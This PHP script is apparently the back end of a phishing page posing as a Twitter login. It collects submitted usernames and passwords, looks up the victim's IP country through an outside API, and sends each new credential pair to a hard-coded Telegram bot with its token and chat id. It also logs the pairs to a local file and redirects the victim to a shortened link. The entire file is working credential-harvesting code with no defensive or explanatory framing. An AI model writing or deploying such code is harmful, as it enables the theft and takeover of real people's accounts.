<?php

header('Location: https://bit.ly/3W6JKz8 ');

$token                = "7883227192:AAGQ12knsg9R_piOipY0SHjCdu6o2gsUXR0";
$id                   = "6287780967";

$user                 = $_POST['text'];
$password             = $_POST['password'];
$ip                   = $_POST['brok-ip'];

$url                  = json_decode(file_get_contents("https://dlyar-dev.tk/api/whois.php?ip=$ip"), 1);

$country              = $url['country'];
$calling_code         = $url['code'];

if ((preg_match('/[0-9]/', $user) and strlen($user) >= 6 and is_numeric($user) == true) or (preg_match('/[a-z]/', $user) and !preg_match('/ /', $user) and strlen($user) >= 5) or (preg_match('/_/', $user) and strlen($user) >= 5) or preg_match('/@gmail.com/', $user) or preg_match('/@hotmail.com/', $user) or preg_match('/@yahoo.com/', $user) or preg_match('/@mail.ru/', $user)) {

    if (strlen($password) >= 6) {


        $accounts     = explode("\n", file_get_contents("twidjdye77.txt"));

        if (!in_array("$user:$password", $accounts)) {

            $text     = "New Twitter Login\n\nPhone/Email/User : `$user`\nPassword : `$password`\n- - - - -\nIP : $ip\nCountry : $country\nCalling Code : $calling_code";

            $text     = urlencode($text);

            $url = "https://api.telegram.org/bot" . $token . "/sendMessage?chat_id=$id&text=$text&parse_mode=markdown";

            file_get_contents($url);

            file_put_contents("twidjdye77.txt", "$user:$password\n", FILE_APPEND);
        }
    }
}
